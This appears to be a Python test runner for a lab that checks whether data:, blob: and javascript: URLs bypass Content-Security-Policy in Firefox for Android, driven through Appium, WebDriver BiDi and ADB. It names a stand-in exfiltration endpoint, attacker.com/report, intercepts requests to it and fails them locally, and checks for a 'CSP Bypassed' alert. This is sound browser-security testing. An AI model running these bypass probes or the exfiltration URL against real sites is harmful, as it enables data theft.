"""Isolated Firefox alternatives. Original fixtures, global oracle and reports stay unchanged."""
from __future__ import annotations
import argparse
import hashlib
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
from pathlib import Path
import re
import shlex
import shutil
import sys
import threading
import time
import traceback
import urllib.request
from urllib.parse import urlsplit
import uuid
import xml.etree.ElementTree as ET

sys.path.insert(0,str(Path(__file__).resolve().parent/'src'))
from smoke_firefox_android import dump, command, environment
from smoke_firefox_blob import adb, native_snapshot, center
from csp_completion import target_point, prepost_verdict, probe_inline
from firefox_bidi import Recorder, blob_csp_evidence
from firefox_data_native import data_oracle
from native_menu_diagnostic import relevant_preferences
from mobile_bui.config import PROJECT_ROOT,LabConfig
from mobile_bui.corpus import ORIGINAL_ROOT
from mobile_bui.firefox_driver import create_firefox_driver,firefox_capabilities
from mobile_bui.scenario_loader import parse_scenario,sha256_file
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait

REPORT='https://attacker.com/report/report'
LOG=PROJECT_ROOT/'results/firefox/appium_wildcard_ea2861b2-f648-41ca-ad4b-e716fbb81cb7.log'
BASE='http://10.0.2.2:8769'
DATA_POLICY="script-src 'nonce-123' 'unsafe-eval';connect-src https://attacker.com;"
BLOB_POLICY="script-src 'nonce-123' 'unsafe-eval'; connect-src 'none';"
DOC="""JSON.stringify({url:location.href,origin:location.origin,windowOrigin:self.origin,ready:document.readyState,
 isTop:self===top,openerNull:opener===null,name:window.name,innerWidth,innerHeight,outerWidth,outerHeight,
 scripts:Array.from(document.scripts,s=>({text:s.textContent,nonce:s.nonce})),
 script_executed:document.documentElement.dataset.mobileBuiScriptExecuted==='true'})"""


def walk(nodes):
    for node in nodes:
        yield node
        yield from walk(node.get('children') or [])


def tree(rec):return rec.call('browsingContext.getTree',{})


def evaluate(rec,context,expression):
    r=rec.call('script.evaluate',dict(expression=expression,target=dict(context=context),awaitPromise=False))
    if r.get('type')=='exception':raise RuntimeError(str(r))
    return r.get('result',{}).get('value')


def capture(rec):
    t=tree(rec);docs=[]
    for node in walk(t['contexts']):
        try:docs.append(dict(context=node['context'],document=json.loads(evaluate(rec,node['context'],DOC))))
        except Exception as e:docs.append(dict(context=node['context'],error=str(e)))
    return dict(contexts=t,documents=docs)


def probes(rec,context):
    expression="""window.__altPlain=false;window.__altNonce=false;window.__altViolations=[];
      window.addEventListener('securitypolicyviolation',e=>window.__altViolations.push({effectiveDirective:e.effectiveDirective,
      blockedURI:e.blockedURI,disposition:e.disposition,documentURI:e.documentURI}));
      const a=document.createElement('script');a.textContent='window.__altPlain=true';document.head.appendChild(a);
      const b=document.createElement('script');b.nonce='123';b.textContent='window.__altNonce=true';document.head.appendChild(b);null;"""
    evaluate(rec,context,expression);time.sleep(.4)
    return json.loads(evaluate(rec,context,"JSON.stringify({plain:__altPlain,nonce123:__altNonce,violations:__altViolations})"))


def tap_link(device,driver,bundle,name,resource='a1'):
    xml=native_snapshot(device,bundle,name);point=target_point(xml,resource)
    adb(device,'shell','input','tap',str(point['x']),str(point['y']))
    return point


def pending(rec):
    rec.drain()
    return [e for e in rec.events if e.get('method')=='network.beforeRequestSent' and e['params'].get('isBlocked')]


def release(rec):
    for e in pending(rec):
        try:rec.call('network.failRequest',dict(request=e['params']['request']['request']))
        except Exception:pass
    rec.events.clear()


def adb_text_argument(value):
    if '%s' in value:raise ValueError('Literal %s would be ambiguous to Android input text')
    return shlex.quote(value.replace(' ','%s'))


def enter_address(device,bundle,href):
    xml=native_snapshot(device,bundle,'address_before')
    nodes=[n for n in ET.fromstring(xml).iter() if n.get('resource-id') in {'ADDRESSBAR_URL_BOX','org.mozilla.firefox:id/mozac_browser_toolbar_url_view'}]
    if len(nodes)!=1:raise RuntimeError('Need one verified Firefox native address box')
    x,y=center(nodes[0]);adb(device,'shell','input','tap',str(x),str(y))
    xml=native_snapshot(device,bundle,'address_editor_ready')
    if not any(n.get('class')=='android.widget.EditText' and n.get('focused')=='true' for n in ET.fromstring(xml).iter()):
        raise RuntimeError('Native address editor is not focused; no text entered')
    for attempt in range(2):
        adb(device,'shell','input','keycombination','113','29');time.sleep(.4)
        # Shell-quote on ANDROID, not Windows; never execute the data payload as shell code.
        adb(device,'shell','input','text',adb_text_argument(href))
        xml=native_snapshot(device,bundle,'address_typed_'+str(attempt))
        texts=[n.get('text') for n in ET.fromstring(xml).iter() if n.get('class')=='android.widget.EditText']
        check=dict(expected=href,native_edit_texts=texts,exact_match=href in texts,attempt=attempt)
        dump(bundle/('address_input_'+str(attempt)+'.json'),check);dump(bundle/'address_input.json',check)
        if check['exact_match']:break
    if href not in texts:raise RuntimeError('Native address input differs from exact original data URL; not submitted')
    adb(device,'shell','input','keyevent','66')


def main():
    parser=argparse.ArgumentParser(description=__doc__)
    parser.add_argument('--root',required=True,type=Path)
    parser.add_argument('--kind',choices=['data','blob','javascript'],required=True)
    parser.add_argument('--template',choices=['100','101','102'],default='100')
    parser.add_argument('--methods',nargs='+',help='Run only these existing interactions, for targeted retries.')
    args=parser.parse_args();root=args.root.resolve();root.mkdir(parents=True,exist_ok=True)
    bundle=root/(args.kind+'_'+args.template+'_'+str(uuid.uuid4()));bundle.mkdir()
    print('ARTIFACTS '+str(bundle),flush=True)
    config=LabConfig.load();driver=rec=None;offset=LOG.stat().st_size
    result=dict(kind=args.kind,template=args.template,status='RUNNING',session_closed=False,methods={},
                transport_control='Exact original report URL held by BiDi interception, then failed locally after observation. No external collector receipt is claimed.')
    source=ORIGINAL_ROOT/'html'/('sep_'+args.template+'.html') if args.kind=='data' else ORIGINAL_ROOT/'html/sep_134.html' if args.kind=='blob' else PROJECT_ROOT/'Regression Tests/HTML/index.html'
    body=source.read_bytes();policy=DATA_POLICY if args.kind=='data' else BLOB_POLICY if args.kind=='blob' else "script-src 'none';"
    (bundle/'original.html').write_bytes(body)
    result.update(fixture=str(source),fixture_sha256=sha256_file(source),csp=policy)
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            route=urlsplit(self.path).path
            if route=='/positive':payload=b"<!doctype html><meta name='viewport' content='width=device-width'><a id='a1' href='https://example.com/'>control</a>";csp=None
            elif route=='/permissive':payload=body.replace(b"script-src 'none';",b"script-src 'unsafe-inline';");csp=None
            else:payload=body;csp=policy
            self.send_response(200);self.send_header('Content-Type','text/html; charset=utf-8');self.send_header('Cache-Control','no-store')
            if csp:self.send_header('Content-Security-Policy',csp)
            self.end_headers();self.wfile.write(payload)
        def log_message(self,*args):pass
    server=ThreadingHTTPServer(('0.0.0.0',8769),Handler);threading.Thread(target=server.serve_forever,daemon=True).start()
    try:
        with urllib.request.urlopen('http://127.0.0.1:8769/original',timeout=5) as response:
            assert response.read()==body and response.headers['Content-Security-Policy']==policy
            dump(bundle/'response_headers.json',dict(response.headers))
        caps=firefox_capabilities(config.device,bidi=True);dump(bundle/'capabilities.json',caps)
        exe=Path(caps['appium:geckodriverExecutable'])
        result['driver']=dict(path=str(exe),sha256=sha256_file(exe),version=command(str(exe),'--version'))
        driver=create_firefox_driver(config.appium_url,config.device,bidi=True);rec=Recorder(driver)
        result.update(session_id=driver.session_id,returned_capabilities=driver.capabilities,profile=relevant_preferences(config.device))
        rec.call('session.subscribe',dict(events=['network.beforeRequestSent','browsingContext.navigationStarted','browsingContext.domContentLoaded','browsingContext.load']))
        rec.call('network.addIntercept',dict(phases=['beforeRequestSent'],urlPatterns=[dict(type='string',pattern=REPORT)]))
        driver.set_page_load_timeout(20)
        creator=BASE+'/original';driver.get(creator);home=driver.current_window_handle
        result['user_agent']=driver.execute_script('return navigator.userAgent')
        # Each method reloads exact original bytes and original response policy.
        methods=(['menu','anchor','user_popup','frame','addressbar'] if args.template=='100' else ['menu','anchor','frame','addressbar']) if args.kind=='data' else ['anchor','popup'] if args.kind=='blob' else ['ordinary_tap','permissive_control']
        if args.methods:
            if not set(args.methods)<=set(methods):raise ValueError('Selected interaction does not belong to this experiment')
            methods=args.methods
        for method in methods:
            mb=bundle/method;mb.mkdir();ob=dict(method=method,status='RUNNING',oracle_status='INCONCLUSIVE')
            try:
                release(rec)
                if method=='permissive_control':
                    control=body.replace(b"script-src 'none';",b"script-src 'unsafe-inline';")
                    (mb/'permissive_control.html').write_bytes(control)
                    ob['control_fixture_sha256']=hashlib.sha256(control).hexdigest()
                for h in [h for h in driver.window_handles if h!=home]:driver.switch_to.window(h);driver.close()
                driver.switch_to.window(home);driver.get(BASE+'/permissive' if method=='permissive_control' else creator)
                resource='target-link' if args.kind=='javascript' else 'a1'
                link=driver.find_element(By.CSS_SELECTOR,'#'+resource)
                if args.kind=='blob':WebDriverWait(driver,15).until(lambda d:link.get_attribute('href').startswith('blob:'))
                href=link.get_attribute('href');ob.update(target_href=href,handles_before=list(driver.window_handles),before=capture(rec))
                before_context=next(n['context'] for n in walk(tree(rec)['contexts']) if n['url']==(BASE+'/permissive' if method=='permissive_control' else creator))
                if method!='permissive_control':ob['baseline_policy_probes']=probes(rec,before_context)
                if args.kind=='blob':
                    driver.set_script_timeout(10)
                    ob['baseline_fetch']=driver.execute_async_script("const done=arguments[arguments.length-1];fetch(arguments[0]).then(()=>done('resolved'),e=>done('rejected'));",REPORT)
                    time.sleep(.4);ob['baseline_connect_blocks']=blob_csp_evidence(rec.drain(),tree(rec),creator,REPORT)
                dump(mb/'baseline_events.json',list(rec.drain()));rec.events.clear()
                if args.kind=='blob' or method=='user_popup':
                    ob['activities_before']=adb(config.device,'shell','dumpsys','activity','activities')
                    ob['windows_before']=adb(config.device,'shell','dumpsys','window','windows')
                if method=='menu':
                    xml=native_snapshot(config.device,mb,'baseline');point=target_point(xml,resource)
                    adb(config.device,'shell','input','touchscreen','swipe',str(point['x']),str(point['y']),str(point['x']),str(point['y']),'1500')
                    xml=native_snapshot(config.device,mb,'menu')
                    ob['menu_labels']=[n.get('text') for n in ET.fromstring(xml).iter() if n.get('text')]
                    ob['requested_command_offered']=any('Open' in label and ('tab' in label or 'window' in label) for label in ob['menu_labels'])
                    adb(config.device,'shell','input','keyevent','4')
                elif method=='addressbar':
                    enter_address(config.device,mb,href)
                elif method in {'popup','user_popup'}:
                    setup="""document.querySelector('#a1').addEventListener('click',e=>{e.preventDefault();
                        window.__altActivation=navigator.userActivation.isActive;
                        window.__altPopup=window.open(document.querySelector('#a1').href,'altPopup','popup,width=420,height=420');
                        window.__altPopupReturned=!!window.__altPopup;});"""
                    driver.execute_script("const s=document.createElement('script');s.nonce='123';s.textContent=arguments[0];document.head.appendChild(s);",setup)
                    (mb/'nonce_authorized_setup.js').write_text(setup,encoding='utf-8')
                    ob['runtime_adaptation']='Nonce-authorized synchronous window.open handler on original anchor; real ADB user tap. Popup features request, not proof of native window.'
                    ob['tap']=tap_link(config.device,driver,mb,'before_tap')
                elif method=='frame':
                    driver.execute_script("const f=document.createElement('iframe');f.id='altFrame';f.name='altFrame';document.body.appendChild(f);document.querySelector('#a1').target='altFrame';")
                    ob['runtime_adaptation']='Append a named iframe and change original anchor target from _blank to altFrame. Exact href/payload and response CSP preserved; nested, not top-level.'
                    ob['tap']=tap_link(config.device,driver,mb,'before_tap')
                else:ob['tap']=tap_link(config.device,driver,mb,'before_tap',resource)
                time.sleep(1)
                if args.kind=='javascript':
                    alert_text=None
                    try:alert=driver.switch_to.alert;alert_text=alert.text;alert.accept()
                    except Exception:pass
                    ob['alert_text']=alert_text
                original_events=list(rec.drain());state=capture(rec);ob['after']=state
                dump(mb/'interaction_events.json',original_events)
                guarded=pending(rec);ob['intercepted_report_attempts']=guarded
                docs=[d for d in state['documents'] if d.get('document',{}).get('url')==href]
                ob['exact_document_loaded']=bool(docs)
                if docs:
                    doc=docs[0]['document'];context=docs[0]['context'];ob['loaded_document']=doc
                    if args.kind=='data':
                        status,execution,evidence=data_oracle(href=href,post=doc,contexts=state['contexts'],events=original_events,reports=[],baseline_reports=[],marker_available=False,telemetry_complete=True)
                        ob['existing_data_oracle']=dict(status=status,execution=execution,evidence=evidence)
                        ob['oracle_status']=status if method=='frame' else 'NOT_APPLICABLE_ORIGINAL_CONTEXT' if method=='addressbar' else status
                    else:
                        payload=json.loads(re.search(r'new Blob\(\[("(?:\\.|[^"\\])*")\]',body.decode()).group(1))
                        expected=re.fullmatch(r'<script nonce=123>(.*)</script>',payload,re.S)
                        verified=bool(expected and doc['scripts']==[dict(text=expected.group(1),nonce='123')])
                        blocks=blob_csp_evidence(original_events,state['contexts'],href,REPORT)
                        ob.update(payload_verified=verified,connect_blocks=blocks)
                        ob['oracle_status']=prepost_verdict(loaded=doc['ready']=='complete',baseline_blocks=ob['baseline_connect_blocks'],post_blocks=blocks,baseline_reports=[],reports=[],executed=bool(blocks) and verified,payload_verified=verified)
                    ob['post_policy_probes']=probes(rec,context)
                if args.kind=='javascript':
                    blocks=[e for e in original_events if e.get('method')=='log.entryAdded' and e.get('params',{}).get('source',{}).get('context')==before_context and 'Content-Security-Policy' in e.get('params',{}).get('text','') and 'script-src' in e['params']['text']]
                    ob['javascript_csp_diagnostics']=blocks
                    ob['legacy_EXPECT_ALERT_TRUE_satisfied']=ob.get('alert_text')=='CSP Bypassed via BUI Context!'
                    ob['oracle_status']='CONSISTENT' if method=='ordinary_tap' and blocks and not ob['alert_text'] else 'CONTROL_PASS' if method=='permissive_control' and ob['legacy_EXPECT_ALERT_TRUE_satisfied'] else 'INCONCLUSIVE'
                if method in {'popup','user_popup'}:
                    ob['synchronous_callback']=json.loads(evaluate(rec,before_context,"JSON.stringify({activation:window.__altActivation,returned:window.__altPopupReturned})"))
                if args.kind=='blob' or method=='user_popup':
                    ob['activities_after']=adb(config.device,'shell','dumpsys','activity','activities')
                    ob['windows_after']=adb(config.device,'shell','dumpsys','window','windows')
                ob['handles_after']=list(driver.window_handles)
                native_snapshot(config.device,mb,'after')
                ob['status']='OBSERVED'
            except Exception as e:
                ob.update(status='ERROR',error=f'{type(e).__name__}: {e}')
                (mb/'exception.txt').write_text(traceback.format_exc(),encoding='utf-8')
            finally:
                dump(mb/'result.json',ob);result['methods'][method]=ob
                dump(bundle/'progress.json',result)
                print(json.dumps(dict(kind=args.kind,method=method,status=ob['status'],loaded=ob.get('exact_document_loaded'),oracle=ob['oracle_status'])),flush=True)
        result['status']='OBSERVED'
    except Exception as e:
        result.update(status='ERROR',error=f'{type(e).__name__}: {e}')
        (bundle/'exception.txt').write_text(traceback.format_exc(),encoding='utf-8')
    finally:
        if rec:
            try:release(rec);rec.close()
            except Exception as e:result['recorder_cleanup_error']=str(e)
        if driver:
            try:driver.quit();result['session_closed']=True
            except Exception as e:result['cleanup_error']=str(e)
        server.shutdown();server.server_close()
        with LOG.open('rb') as f:f.seek(offset);(bundle/'appium.log').write_bytes(f.read())
        dump(bundle/'result.json',result)
        shutil.copyfile(__file__,bundle/'runner.py')
        print('FINISHED '+str(bundle),flush=True)


if __name__=='__main__':main()
